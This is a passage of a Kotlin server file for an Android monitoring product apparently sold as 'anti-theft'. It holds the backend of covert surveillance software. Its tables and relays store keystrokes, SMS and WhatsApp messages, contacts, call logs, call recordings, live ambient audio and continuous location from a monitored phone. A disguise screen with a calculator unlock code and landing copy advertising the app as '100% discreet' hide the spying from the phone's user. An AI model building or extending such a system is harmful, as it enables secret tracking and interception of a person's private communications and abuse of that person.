package com.androidprotect.server

import io.ktor.http.HttpStatusCode
import io.ktor.http.content.*
import io.ktor.serialization.kotlinx.json.*
import io.ktor.server.application.*
import io.ktor.server.engine.*
import io.ktor.server.http.content.*
import io.ktor.server.netty.*
import io.ktor.server.plugins.contentnegotiation.*
import io.ktor.server.request.*
import io.ktor.server.response.*
import io.ktor.server.routing.*
import io.ktor.server.websocket.*
import io.ktor.websocket.*
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.launch
import kotlinx.coroutines.channels.ClosedReceiveChannelException
import kotlinx.serialization.Serializable
import kotlinx.serialization.encodeToString
import kotlinx.serialization.json.Json
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.addJsonObject
import kotlinx.serialization.json.booleanOrNull
import kotlinx.serialization.json.buildJsonArray
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.intOrNull
import kotlinx.serialization.json.jsonArray
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.jsonPrimitive
import kotlinx.serialization.json.longOrNull
import kotlinx.serialization.json.put
import kotlinx.serialization.json.putJsonObject
import java.io.File
import java.security.MessageDigest
import java.security.SecureRandom
import java.time.Duration
import java.util.Base64
import java.util.UUID
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.LinkedBlockingQueue
import org.jetbrains.exposed.sql.*
import org.jetbrains.exposed.sql.SqlExpressionBuilder.eq
import org.jetbrains.exposed.sql.SqlExpressionBuilder.neq
import org.jetbrains.exposed.sql.SqlExpressionBuilder.less
import org.jetbrains.exposed.sql.transactions.transaction
import com.zaxxer.hikari.HikariConfig
import com.zaxxer.hikari.HikariDataSource
import software.amazon.awssdk.auth.credentials.AwsBasicCredentials
import software.amazon.awssdk.auth.credentials.StaticCredentialsProvider
import software.amazon.awssdk.regions.Region
import software.amazon.awssdk.services.s3.S3Client
import software.amazon.awssdk.services.s3.model.PutObjectRequest
import software.amazon.awssdk.services.s3.model.ListObjectsV2Request
import software.amazon.awssdk.services.s3.model.GetObjectRequest
import software.amazon.awssdk.services.s3.model.DeleteObjectRequest
import software.amazon.awssdk.services.s3.model.DeleteObjectsRequest
import software.amazon.awssdk.services.s3.model.ObjectIdentifier
import software.amazon.awssdk.core.sync.RequestBody
import java.net.URI

// Active device connections: deviceId -> WebSocketSession
val deviceSessions = ConcurrentHashMap<String, WebSocketSession>()

// Active dashboard connections: WebSocketSession -> userId (0 = legacy/unauthenticated)
val dashboardSessions = ConcurrentHashMap<WebSocketSession, Int>()

// deviceId -> ownerId cache (avoids repeated DB lookups)
val deviceOwnerCache = ConcurrentHashMap<String, Int>()

// Permanently deleted (banned) device IDs — loaded from DB on startup.
// Devices in this set are rejected on WebSocket connect so they can never re-register.
val bannedDeviceIds = ConcurrentHashMap.newKeySet<String>()

// deviceId -> last connection timestamp (debounce rapid reconnects)
val deviceConnectTimestamps = ConcurrentHashMap<String, Long>()

// Live audio streaming: deviceToken -> expiry timestamp (panel requested listening)
val liveListenExpiry = ConcurrentHashMap<String, Long>()
// Live audio streaming: deviceToken -> (sampleRate, PCM) chunk queue
val liveChunkQueues = ConcurrentHashMap<String, LinkedBlockingQueue<Pair<Int, ByteArray>>>()

// JSON configuration for packets ensuring defaults like packet type are always serialized
val packetJson = Json { encodeDefaults = true }

// Cloudflare R2 S3-compatible Credentials
val r2AccessKey = System.getenv("R2_ACCESS_KEY_ID")
val r2SecretKey = System.getenv("R2_SECRET_ACCESS_KEY")
val r2AccountId = System.getenv("R2_ACCOUNT_ID")
val r2BucketName = System.getenv("R2_BUCKET") ?: "androidprotect"
val r2PublicUrl = System.getenv("R2_PUBLIC_URL")?.removeSuffix("/") ?: "https://pub-11e760d190144a9ebefb7cdd1a9fdcfc.r2.dev"

// Scope for fire-and-forget background jobs (e.g. R2 mirror after the client already got its response).
// SupervisorJob so one failure does not cancel siblings; IO dispatcher for blocking S3/file work.
val backgroundScope = CoroutineScope(SupervisorJob() + Dispatchers.IO)

// Reverse-geocode cache: "lat3,lng3" → (result, expiry timestamp).
// Key is rounded to 3 decimal places (~110m grid) so nearby points share entries.
val geocodeCache = ConcurrentHashMap<String, Pair<Map<String, String>, Long>>()
private const val GEOCODE_CACHE_TTL_MS = 24L * 60 * 60 * 1000
private const val GEOCODE_CACHE_MAX = 2000

// ─── Location helpers ─────────────────────────────────────────────────────────

/** Haversine distance in meters between two WGS-84 lat/lng points */
fun distanceMeters(lat1: Double, lng1: Double, lat2: Double, lng2: Double): Double {
    val R = 6371000.0
    val dLat = Math.toRadians(lat2 - lat1)
    val dLng = Math.toRadians(lng2 - lng1)
    val a = Math.sin(dLat / 2) * Math.sin(dLat / 2) +
            Math.cos(Math.toRadians(lat1)) * Math.cos(Math.toRadians(lat2)) *
            Math.sin(dLng / 2) * Math.sin(dLng / 2)
    return R * 2 * Math.atan2(Math.sqrt(a), Math.sqrt(1 - a))
}

/** Reverse geocode via Nominatim with an in-memory 24h cache (~110m grid). Returns null on failure. */
fun nominatimGeocode(lat: Double, lng: Double): Map<String, String>? {
    val key = "${"%.3f".format(lat)},${"%.3f".format(lng)}"
    val now = System.currentTimeMillis()
    geocodeCache[key]?.let { (result, expiry) ->
        if (now < expiry) return result
        geocodeCache.remove(key)
    }
    val result = nominatimGeocodeRaw(lat, lng) ?: return null
    // Re-check in case another coroutine stored a fresh entry while we were fetching
    geocodeCache[key]?.let { (cached, expiry) -> if (now < expiry) return cached }
    if (geocodeCache.size >= GEOCODE_CACHE_MAX) {
        geocodeCache.entries.sortedBy { it.value.second }.take(200).forEach { geocodeCache.remove(it.key) }
    }
    geocodeCache.putIfAbsent(key, Pair(result, now + GEOCODE_CACHE_TTL_MS))
    return result
}

/** Raw Nominatim HTTP call (blocking, call from backgroundScope). Returns null on failure. */
fun nominatimGeocodeRaw(lat: Double, lng: Double): Map<String, String>? {
    return try {
        val url = "https://nominatim.openstreetmap.org/reverse?lat=$lat&lon=$lng&format=json&accept-language=pt-BR"
        val client = java.net.http.HttpClient.newBuilder()
            .connectTimeout(java.time.Duration.ofSeconds(10))
            .build()
        val request = java.net.http.HttpRequest.newBuilder()
            .uri(java.net.URI.create(url))
            .header("User-Agent", "AndroidProtect/1.0 (contact@androidprotect.app)")
            .header("Accept-Language", "pt-BR,pt;q=0.9,en;q=0.8")
            .timeout(java.time.Duration.ofSeconds(10))
            .GET()
            .build()
        val response = client.send(request, java.net.http.HttpResponse.BodyHandlers.ofString())
        if (response.statusCode() != 200) return null
        val json = Json.parseToJsonElement(response.body()).jsonObject
        val addr = json["address"]?.jsonObject ?: return null
        val displayName = json["display_name"]?.jsonPrimitive?.content ?: ""
        mapOf(
            "address"      to displayName,
            "street"       to (addr["road"]?.jsonPrimitive?.content
                            ?: addr["pedestrian"]?.jsonPrimitive?.content
                            ?: addr["path"]?.jsonPrimitive?.content
                            ?: addr["footway"]?.jsonPrimitive?.content
                            ?: addr["cycleway"]?.jsonPrimitive?.content
                            ?: ""),
            "number"       to (addr["house_number"]?.jsonPrimitive?.content ?: ""),
            "neighborhood" to (addr["suburb"]?.jsonPrimitive?.content
                            ?: addr["neighbourhood"]?.jsonPrimitive?.content
                            ?: addr["quarter"]?.jsonPrimitive?.content
                            ?: ""),
            "city"         to (addr["city"]?.jsonPrimitive?.content
                            ?: addr["town"]?.jsonPrimitive?.content
                            ?: addr["village"]?.jsonPrimitive?.content
                            ?: addr["municipality"]?.jsonPrimitive?.content
                            ?: ""),
            "state"        to (addr["state"]?.jsonPrimitive?.content
                            ?: addr["region"]?.jsonPrimitive?.content
                            ?: ""),
            "country"      to (addr["country"]?.jsonPrimitive?.content ?: "")
        )
    } catch (e: Exception) {
        println("Nominatim geocode error: ${e.message}")
        null
    }
}

val s3Client: S3Client? by lazy {
    if (!r2AccessKey.isNullOrBlank() && !r2SecretKey.isNullOrBlank() && !r2AccountId.isNullOrBlank()) {
        println("R2 STORAGE: Configuring Cloudflare R2 S3-Compatible Client for account $r2AccountId")
        try {
            val credentials = AwsBasicCredentials.create(r2AccessKey, r2SecretKey)
            S3Client.builder()
                .credentialsProvider(StaticCredentialsProvider.create(credentials))
                .endpointOverride(URI.create("https://$r2AccountId.r2.cloudflarestorage.com"))
                .region(Region.US_EAST_1)
                .build()
        } catch (e: Exception) {
            println("R2 STORAGE: Failed to build R2 client: ${e.message}")
            null
        }
    } else {
        println("R2 STORAGE: Cloudflare R2 credentials not found. Falling back to local disk storage.")
        null
    }
}

// Structure for tracking device info in memory relays
@Serializable
data class DeviceInfo(
    val deviceId: String,
    val model: String = "Android Device",
    val battery: Int = 100,
    val isCharging: Boolean = false,
    val isOnline: Boolean = true,
    val displayName: String = "",
    val isActive: Boolean = true,
    val trialStartedAt: Long? = null,
    val lastSeen: Long = 0,
    val avatarUrl: String = "",
    val waitStartedAt: Long? = null
)

@Serializable
data class DeviceConnectedPacket(
    val type: String = "DEVICE_CONNECTED",
    val device: DeviceInfo
)

@Serializable
data class DeviceDisconnectedPacket(
    val type: String = "DEVICE_DISCONNECTED",
    val deviceId: String
)

@Serializable
data class DeviceListPacket(
    val type: String = "DEVICE_LIST",
    val devices: List<DeviceInfo>,
    val maxDevices: Int = 1
)

@Serializable
data class ErrorPacket(
    val type: String = "ERROR",
    val message: String
)

@Serializable
data class TelemetryPoint(
    val lat: Double,
    val lng: Double,
    val accuracy: Double,
    val timestamp: Long
)

@Serializable
data class LogItem(
    val message: String,
    val type: String,
    val timestamp: Long
)

// SQL Tables Definitions using Exposed
object UsersTable : Table("users") {
    val id         = integer("id").autoIncrement()
    val email      = varchar("email", 255).uniqueIndex()
    val username   = varchar("username", 100)
    val passHash   = varchar("pass_hash", 255)
    val linkToken  = varchar("link_token", 20).uniqueIndex() // code entered in Android app
    val createdAt  = long("created_at")
    val maxDevices = integer("max_devices").default(1)       // plan device slot limit
    override val primaryKey = PrimaryKey(id)
}

object SessionsTable : Table("sessions") {
    val token     = varchar("token", 100)
    val userId    = integer("user_id")
    val expiresAt = long("expires_at")
    override val primaryKey = PrimaryKey(token)
}

object DevicesTable : Table("devices") {
    val id             = varchar("id", 50)
    val model          = varchar("model", 100)
    val battery        = integer("battery")
    val isCharging     = bool("is_charging")
    val isOnline       = bool("is_online")
    val lastSeen       = long("last_seen")
    val ownerId        = integer("owner_id").nullable()       // null = not yet linked
    val displayName    = varchar("display_name", 150).default("")
    val isActive       = bool("is_active").default(true)      // within plan slot
    val trialStartedAt = long("trial_started_at").nullable()  // non-null → in 7-day trial
    val avatarUrl      = varchar("avatar_url", 500).default("")
    val waitStartedAt  = long("wait_started_at").nullable()   // non-null → 48h wait after swap

    override val primaryKey = PrimaryKey(id)
}

object TelemetryTable : Table("telemetry") {
    val id = integer("id").autoIncrement()
    val deviceId = varchar("device_id", 50)
    val lat = double("lat")
    val lng = double("lng")
    val accuracy = double("accuracy")
    val timestamp = long("timestamp")

    override val primaryKey = PrimaryKey(id)
}

// Persistent geocoded location history (one entry per significant location change)
object LocationHistoryTable : Table("location_history") {
    val id           = integer("id").autoIncrement()
    val deviceId     = varchar("device_id", 50)
    val lat          = double("lat")
    val lng          = double("lng")
    val accuracy     = double("accuracy")
    val address      = varchar("address", 500).default("")      // full display name
    val street       = varchar("street", 200).default("")       // road/street name
    val number       = varchar("number", 50).default("")        // house number
    val neighborhood = varchar("neighborhood", 200).default("") // suburb/bairro
    val city         = varchar("city", 200).default("")         // city/town/village
    val state        = varchar("state", 200).default("")        // state/region
    val country      = varchar("country", 100).default("")      // country
    val timestamp    = long("timestamp")
    override val primaryKey = PrimaryKey(id)
}

object LogsTable : Table("security_logs") {
    val id = integer("id").autoIncrement()
    val deviceId = varchar("device_id", 50)
    val message = text("message")
    val logType = varchar("log_type", 20)
    val timestamp = long("timestamp")

    override val primaryKey = PrimaryKey(id)
}

object MessagesTable : Table("messages") {
    val id = integer("id").autoIncrement()
    val deviceId = varchar("device_id", 50)
    val direction = varchar("direction", 10) // "out" = sent, "in" = received
    val address = varchar("address", 100).default("") // phone number, contact or group name (stable id)
    val name = varchar("name", 100).default("") // display name of the contact/profile
    val content = text("content")
    val origin = varchar("source", 20).default("sms") // "sms" or "whatsapp"
    val timestamp = long("timestamp")

    override val primaryKey = PrimaryKey(id)
}

object ContactsTable : Table("contacts") {
    val id       = integer("id").autoIncrement()
    val deviceId = varchar("device_id", 50)
    val name     = varchar("name", 200)
    val phone    = varchar("phone", 100)
    val syncedAt = long("synced_at")
    override val primaryKey = PrimaryKey(id)
}

object CallLogsTable : Table("call_logs") {
    val id       = integer("id").autoIncrement()
    val deviceId = varchar("device_id", 50)
    val name     = varchar("name", 200).default("")
    val number   = varchar("number", 100)
    val callType = varchar("call_type", 20) // "incoming" | "outgoing" | "missed"
    val duration = integer("duration").default(0) // seconds
    val timestamp = long("timestamp")
    override val primaryKey = PrimaryKey(id)
}

object KeylogTable : Table("keylog") {
    val id       = integer("id").autoIncrement()
    val deviceId = varchar("device_id", 50)
    val app      = varchar("app", 200)
    val appLabel = varchar("app_label", 200).default("")
    val text     = text("text")
    val timestamp = long("timestamp")
    override val primaryKey = PrimaryKey(id)
}

// Permanently deleted device IDs. A device present here is rejected on WebSocket
// connect so it can never re-register under any account.
object BannedDevicesTable : Table("banned_devices") {
    val deviceId  = varchar("device_id", 50)
    val deletedAt = long("deleted_at")
    override val primaryKey = PrimaryKey(deviceId)
}

// Devices registered via the Gravador (voice recorder) app — each physical phone has its own row
object GravadorDevicesTable : Table("gravador_devices") {
    val id          = integer("id").autoIncrement()
    val deviceToken = varchar("device_token", 50).uniqueIndex()
    val ownerId     = integer("owner_id")        // references UsersTable.id
    val nickname    = varchar("nickname", 100)
    val createdAt   = long("created_at")
    val lastAudioAt = long("last_audio_at").nullable()
    override val primaryKey = PrimaryKey(id)
}

// Single-row table (id is always 1) storing the public landing page content as a JSON blob.
// Kept schema-free on purpose so admin-landing.js can add/edit fields without migrations.
object LandingContentTable : Table("landing_content") {
    val id = integer("id")
    val contentJson = text("content_json")
    val updatedAt = long("updated_at")
    override val primaryKey = PrimaryKey(id)
}

// Single-row table (id=1) storing the AuthGate screen appearance config.
object DisguiseConfigTable : Table("disguise_config") {
    val id          = integer("id")
    val configJson  = text("config_json")
    val updatedAt   = long("updated_at")
    override val primaryKey = PrimaryKey(id)
}

// Terms of Use acceptance log
object TermsAcceptanceTable : Table("terms_acceptance") {
    val id          = integer("id").autoIncrement()
    val deviceId    = varchar("device_id", 50).default("")
    val userId      = varchar("user_id", 50).nullable()
    val ip          = varchar("ip", 64).default("")
    val appVersion  = varchar("app_version", 20).default("")
    val platform    = varchar("platform", 20).default("android")
    val acceptedAt  = long("accepted_at")
    override val primaryKey = PrimaryKey(id)
}

val DEFAULT_DISGUISE_CONFIG = """{"icon":"🔐","title":"Protect","subtitle":"Digite o código do painel ou o e-mail da sua conta","bgColor":"#0A0B10","bgOpacity":100,"bgImageUrl":"","calcUnlockCode":"190"}"""

val DEFAULT_LANDING_CONTENT = """
{
  "hero": {
    "badge": "Segurança Antifurto Inteligente",
    "title": "Proteja seu celular.\nRecupere o controle.",
    "subtitle": "Monitore localização, capture fotos, grave áudio e proteja seus dados remotamente — tudo em tempo real, direto do seu painel.",
    "ctaPrimary": "Baixar o App",
    "ctaSecondary": "Ver Planos"
  },
  "stats": [
    { "value": "100%", "label": "Discreto" },
    { "value": "24/7", "label": "Monitoramento" },
    { "value": "< 5s", "label": "Tempo de Resposta" }
  ],
  "carousel": [],
  "videos": { "demo": [], "install": [] },
  "features": [
    { "icon": "fa-solid fa-location-crosshairs", "title": "Localização em Tempo Real", "description": "Acompanhe a posição exata do dispositivo no mapa, com histórico de rotas e ruas percorridas." },
    { "icon": "fa-solid fa-camera-rotate", "title": "Câmeras Remotas", "description": "Ative a câmera frontal ou traseira e veja o que está acontecendo ao vivo, a qualquer momento." },
    { "icon": "fa-solid fa-microphone", "title": "Áudio Ambiente", "description": "Grave o som do ambiente remotamente para saber exatamente o que está acontecendo perto do aparelho." },
    { "icon": "fa-brands fa-whatsapp", "title": "Mensagens Monitoradas", "description": "Veja mensagens de WhatsApp e SMS recebidas e enviadas, tudo organizado como um chat." },
    { "icon": "fa-solid fa-triangle-exclamation", "title": "Alarme Antifurto", "description": "Dispare sirene, flash e vibração remotamente para localizar o aparelho ou assustar quem o pegou." },
    { "icon": "fa-solid fa-folder-open", "title": "Explorador de Arquivos", "description": "Navegue pelos arquivos do dispositivo remotamente e baixe o que precisar." },
    { "icon": "fa-solid fa-desktop", "title": "Espelhamento de Tela", "description": "Veja a tela do dispositivo em tempo real, direto do seu painel." },
    { "icon": "fa-solid fa-bell", "title": "Alertas Instantâneos", "description": "Receba notificações imediatas de eventos importantes no dispositivo monitorado." }
  ],
  "pricing": {
    "note": "Cancele quando quiser. Sem fidelidade.",
    "plans": [
      { "id": "monthly", "name": "Mensal", "price": "29,90", "period": "/mês", "badge": "", "featured": false, "maxDevices": 1, "features": ["1 aparelho monitorado", "Monitoramento completo", "Localização em tempo real", "Câmeras e áudio remotos", "Suporte via WhatsApp"] },
      { "id": "quarterly", "name": "Trimestral", "price": "79,90", "period": "/3 meses", "badge": "Economize 11%", "featured": false, "maxDevices": 2, "features": ["Até 2 aparelhos", "Tudo do plano Mensal", "Histórico de localização estendido", "Prioridade no suporte"] },
      { "id": "semiannual", "name": "Semestral", "price": "139,90", "period": "/6 meses", "badge": "Mais Popular", "featured": true, "maxDevices": 3, "features": ["Até 3 aparelhos", "Tudo do plano Trimestral", "Backup de mídias na nuvem", "Suporte prioritário"] },
      { "id": "annual", "name": "Anual", "price": "239,90", "period": "/ano", "badge": "Economize 33%", "featured": false, "maxDevices": 5, "features": ["Até 5 aparelhos", "Tudo do plano Semestral", "Suporte prioritário 24/7", "Melhor custo-benefício"] }
    ]
  },
  "apk": { "url": "", "version": "1.8.0", "size": "8.6 MB", "updatedAt": 0 },
  "footer": {
    "companyName": "AndroidProtect",
    "tagline": "Proteção antifurto inteligente para o seu Android.",
    "supportEmail": "suporte@appbr.pro",
    "whatsapp": ""
  }
}
""".trimIndent()

@Serializable
data class UserInfo(
    val id: Int,
    val username: String,
    val email: String,
    val linkToken: String
)

@Serializable
data class AuthResponse(
    val token: String,
    val user: UserInfo
)

// ── Password & token utilities ─────────────────────────────────────────────

private const val PBKDF2_ITERATIONS = 120_000
private const val PBKDF2_KEY_LENGTH = 256

fun hashPassword(password: String): String {
    val salt = ByteArray(16).also { SecureRandom().nextBytes(it) }
    val saltB64 = Base64.getEncoder().encodeToString(salt)
    val spec = javax.crypto.spec.PBEKeySpec(password.toCharArray(), salt, PBKDF2_ITERATIONS, PBKDF2_KEY_LENGTH)
    val hash = javax.crypto.SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256").generateSecret(spec).encoded
    val hashB64 = Base64.getEncoder().encodeToString(hash)
    return "pbkdf2:$PBKDF2_ITERATIONS:$saltB64:$hashB64"
}

// True if `stored` used the legacy single-round SHA-256 format and should be
// upgraded to PBKDF2 the next time the caller has the plaintext password (e.g. on login).
fun isLegacyPasswordHash(stored: String): Boolean = !stored.startsWith("pbkdf2:")

fun verifyPassword(password: String, stored: String): Boolean {
    if (stored.startsWith("pbkdf2:")) {
        val parts = stored.split(":")
        if (parts.size != 4) return false
        val iterations = parts[1].toIntOrNull() ?: return false
        val salt = Base64.getDecoder().decode(parts[2])
        val expected = Base64.getDecoder().decode(parts[3])
        val spec = javax.crypto.spec.PBEKeySpec(password.toCharArray(), salt, iterations, expected.size * 8)
        val actual = javax.crypto.SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256").generateSecret(spec).encoded
        return MessageDigest.isEqual(actual, expected)
    }
    // Legacy format: "$saltB64:$sha256Hex" — kept only to verify existing accounts;
    // callers should rehash with hashPassword() after a successful legacy verification.
    val salt = stored.substringBefore(":")
    val expectedHex = stored.substringAfter(":")
    val actualHex = sha256("$salt:$password")
    return MessageDigest.isEqual(actualHex.toByteArray(), expectedHex.toByteArray())
}

fun sha256(input: String): String =
    MessageDigest.getInstance("SHA-256").digest(input.toByteArray())
        .joinToString("") { "%02x".format(it) }

fun getContentType(extension: String): String = when (extension.lowercase()) {
    "jpg", "jpeg" -> "image/jpeg"
    "png" -> "image/png"
    "webp" -> "image/webp"
    "gif" -> "image/gif"
    "mp4" -> "video/mp4"
    "webm" -> "video/webm"
    "mov" -> "video/quicktime"
    "mp3" -> "audio/mpeg"
    "m4a", "aac" -> "audio/aac"
    "ogg" -> "audio/ogg"
    "opus" -> "audio/ogg; codecs=opus"
    "pdf" -> "application/pdf"
    else -> "application/octet-stream"
}

fun generateLinkToken(): String {
    val chars = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789" // no O/0/I/1 to avoid confusion
    val rng = SecureRandom()
    return (1..4).map { chars[rng.nextInt(chars.length)] }.joinToString("") + "-" +
           (1..4).map { chars[rng.nextInt(chars.length)] }.joinToString("")
}

fun generateSessionToken(): String = UUID.randomUUID().toString().replace("-", "")

// Validate session token from Authorization header; returns userId or null
fun getSessionUserId(call: io.ktor.server.application.ApplicationCall): Int? {
    val header = call.request.headers["Authorization"] ?: return null
    if (!header.startsWith("Bearer ")) return null
    val token = header.removePrefix("Bearer ").trim()
    return transaction {
        SessionsTable.select { SessionsTable.token eq token }
            .firstOrNull()
            ?.let {
                if (it[SessionsTable.expiresAt] > System.currentTimeMillis())
                    it[SessionsTable.userId]
                else null
            }
    }
}

// Landing-page CMS is restricted to an admin email allowlist — registration is public,
// so "any authenticated session" is not enough to gate edits to the public marketing site.
// The allowlist is stored in AppSettings (key "landing_admin_email") so the super admin
// can update it at runtime; env var LANDING_ADMIN_EMAILS is used as the initial value.
val landingAdminEmails: Set<String> by lazy {
    (System.getenv("LANDING_ADMIN_EMAILS") ?: "lucas@gmail.com")
        .split(",").map { it.trim().lowercase() }.filter { it.isNotBlank() }.toSet()
}

fun resolvedLandingAdminEmails(): Set<String> {
    return try {
        val dbValue = getSetting("landing_admin_email", "")
        if (dbValue.isNotBlank()) {
            dbValue.split(",").map { it.trim().lowercase() }.filter { it.isNotBlank() }.toSet()
        } else {
            landingAdminEmails
        }
    } catch (_: Exception) {
        landingAdminEmails
    }
}

// Validate the caller is both an authenticated session AND an allowlisted landing admin.
// Responds 401/403 and returns null if not.
suspend fun assertLandingAdmin(call: io.ktor.server.application.ApplicationCall): Int? {
    val userId = getSessionUserId(call)
    if (userId == null) {
        call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
        return null
    }
    val email = transaction { UsersTable.select { UsersTable.id eq userId }.firstOrNull()?.get(UsersTable.email) }
    if (email == null || email.lowercase() !in resolvedLandingAdminEmails()) {
        call.respond(io.ktor.http.HttpStatusCode.Forbidden, mapOf("error" to "Acesso restrito ao administrador"))
        return null
    }
    return userId
}

@Serializable
data class MessageItem(
    val id: Int,
    val direction: String,
    val address: String = "",
    val name: String = "",
    val content: String,
    val source: String = "sms",
    val timestamp: Long
)

// Database Connection Manager (PostgreSQL with HikariCP, falling back to local SQLite)
fun initDatabase() {
    val dbHost = System.getenv("DB_HOST")
    val dbPort = System.getenv("DB_PORT") ?: "5432"
    val dbName = System.getenv("DB_NAME")
    val dbUser = System.getenv("DB_USER")
    val dbPassword = System.getenv("DB_PASSWORD")

    val dataSource = if (!dbHost.isNullOrBlank() && !dbName.isNullOrBlank() && !dbUser.isNullOrBlank()) {
        println("DATABASE: PostgreSQL connection pool detected on $dbHost:$dbPort/$dbName")
        val config = HikariConfig().apply {
            jdbcUrl = "jdbc:postgresql://$dbHost:$dbPort/$dbName"
            driverClassName = "org.postgresql.Driver"
            username = dbUser
            password = dbPassword
            maximumPoolSize = 10
            isAutoCommit = false
            transactionIsolation = "TRANSACTION_READ_COMMITTED"
            validate()
        }
        HikariDataSource(config)
    } else {
        println("DATABASE: No PostgreSQL credentials found. Configuring SQLite local database fallback.")
        val uploadsDir = File("uploads").apply { mkdirs() }
        val config = HikariConfig().apply {
            jdbcUrl = "jdbc:sqlite:${uploadsDir.absolutePath}/database.db"
            driverClassName = "org.xerial.sqlite.Driver"
            maximumPoolSize = 1
            isAutoCommit = false
            transactionIsolation = "TRANSACTION_SERIALIZABLE"
            validate()
        }
        HikariDataSource(config)
    }

    Database.connect(dataSource)

    transaction {
        SchemaUtils.create(UsersTable, SessionsTable, DevicesTable, TelemetryTable, LocationHistoryTable, LogsTable, MessagesTable, LandingContentTable, ContactsTable, CallLogsTable, KeylogTable,
            PlansTable, SubscriptionsTable, PaymentsTable, AppSettingsTable, SuperAdminTable, SuperAdminSessionsTable, BannedDevicesTable, DisguiseConfigTable, TermsAcceptanceTable, GravadorDevicesTable)
        SchemaUtils.createMissingTablesAndColumns(UsersTable, DevicesTable, MessagesTable, ContactsTable, CallLogsTable, KeylogTable,
            PlansTable, SubscriptionsTable, PaymentsTable, AppSettingsTable, SuperAdminTable, SuperAdminSessionsTable, LocationHistoryTable, BannedDevicesTable, DisguiseConfigTable, TermsAcceptanceTable, GravadorDevicesTable) // migrate new columns on existing installs

        // Create performance indexes for the most common query patterns.
        // IF NOT EXISTS makes this safe to re-run on every startup.
        exec("CREATE INDEX IF NOT EXISTS idx_telemetry_device_ts ON telemetry(device_id, timestamp)")
        exec("CREATE INDEX IF NOT EXISTS idx_location_history_device_ts ON location_history(device_id, timestamp)")
        exec("CREATE INDEX IF NOT EXISTS idx_messages_device_ts ON messages(device_id, timestamp)")
        exec("CREATE INDEX IF NOT EXISTS idx_messages_device_addr ON messages(device_id, address)")
        exec("CREATE INDEX IF NOT EXISTS idx_security_logs_device_ts ON security_logs(device_id, timestamp)")
        exec("CREATE INDEX IF NOT EXISTS idx_keylog_device_ts ON keylog(device_id, timestamp)")

        // Reset all devices to offline state initially on server start
        DevicesTable.update {
            it[DevicesTable.isOnline] = false
        }

        // Load banned device IDs into memory for fast rejection on WebSocket connect
        BannedDevicesTable.selectAll().forEach { row ->
            bannedDeviceIds.add(row[BannedDevicesTable.deviceId])
        }

        // Seed the landing page content row on first boot
        if (LandingContentTable.select { LandingContentTable.id eq 1 }.count() == 0L) {
            LandingContentTable.insert {
                it[id] = 1
                it[contentJson] = DEFAULT_LANDING_CONTENT
                it[updatedAt] = System.currentTimeMillis()
            }
        }
        if (DisguiseConfigTable.select { DisguiseConfigTable.id eq 1 }.count() == 0L) {
            DisguiseConfigTable.insert {
                it[id] = 1
                it[configJson] = DEFAULT_DISGUISE_CONFIG
                it[updatedAt] = System.currentTimeMillis()
            }
        }
    }
    // Seed superadmin, plans and settings
    initMonetizationData()
}

// ── R2 Storage Cleanup Helpers ────────────────────────────────────────────────

val ALL_DEVICE_MEDIA_TYPES = listOf(
    "photos", "audio", "screenshots", "screen-recordings",
    "camera-recordings", "call-recordings", "files",
    "whatsapp/images", "whatsapp/videos", "whatsapp/audio", "whatsapp/files"
)

// Retenção por tipo de mídia (ms). Screenshots acumulam muito rápido.
val R2_RETENTION_MS: Map<String, Long> = mapOf(
    "screenshots"        to  7L * 24 * 3600 * 1000,   // 7 dias
    "audio"              to 30L * 24 * 3600 * 1000,   // 30 dias
    "screen-recordings"  to 30L * 24 * 3600 * 1000,
    "camera-recordings"  to 30L * 24 * 3600 * 1000,
    "call-recordings"    to 30L * 24 * 3600 * 1000,
    "files"              to 30L * 24 * 3600 * 1000,
    "whatsapp/videos"    to 30L * 24 * 3600 * 1000,
    "whatsapp/audio"     to 30L * 24 * 3600 * 1000,
    "whatsapp/files"     to 30L * 24 * 3600 * 1000,
    "photos"             to 60L * 24 * 3600 * 1000,   // 60 dias
    "whatsapp/images"    to 60L * 24 * 3600 * 1000
)

fun deleteR2Prefix(s3: S3Client, prefix: String): Int {
    var total = 0
    var token: String? = null
    do {
        val req = ListObjectsV2Request.builder().bucket(r2BucketName).prefix(prefix)
            .also { if (token != null) it.continuationToken(token) }.build()
        val resp = s3.listObjectsV2(req)
        val objs = resp.contents()
        if (objs.isNotEmpty()) {
            val ids = objs.map { ObjectIdentifier.builder().key(it.key()).build() }
            s3.deleteObjects(DeleteObjectsRequest.builder()
                .bucket(r2BucketName)
                .delete(software.amazon.awssdk.services.s3.model.Delete.builder().objects(ids).build())
                .build())
            total += objs.size
        }
        token = if (resp.isTruncated == true) resp.nextContinuationToken() else null
    } while (token != null)
    return total
}

fun deleteDeviceR2Files(s3: S3Client, deviceId: String) {
    for (mediaType in ALL_DEVICE_MEDIA_TYPES) {
        try { deleteR2Prefix(s3, "uploads/$deviceId/$mediaType/") } catch (_: Exception) {}
    }
}

fun deleteOldR2Objects(s3: S3Client, prefix: String, cutoffMs: Long): Int {
    var total = 0
    var token: String? = null
    do {
        val req = ListObjectsV2Request.builder().bucket(r2BucketName).prefix(prefix)
            .also { if (token != null) it.continuationToken(token) }.build()
        val resp = s3.listObjectsV2(req)
        val old = resp.contents().filter { it.lastModified().toEpochMilli() < cutoffMs }
        if (old.isNotEmpty()) {
            val ids = old.map { ObjectIdentifier.builder().key(it.key()).build() }
            s3.deleteObjects(DeleteObjectsRequest.builder()
                .bucket(r2BucketName)
                .delete(software.amazon.awssdk.services.s3.model.Delete.builder().objects(ids).build())
                .build())
            total += old.size
        }
        token = if (resp.isTruncated == true) resp.nextContinuationToken() else null
    } while (token != null)
    return total
}

suspend fun runR2OrphanCleanup(s3: S3Client) {
    println("R2 ORPHAN CLEANUP: Iniciando varredura de prefixos órfãos...")
    val activeIds: Set<String> = transaction {
        DevicesTable.selectAll().map { it[DevicesTable.id] }.toSet()
    }
    val r2DeviceIds = mutableSetOf<String>()
    var token: String? = null
    do {
        val req = ListObjectsV2Request.builder()
            .bucket(r2BucketName).prefix("uploads/").delimiter("/")
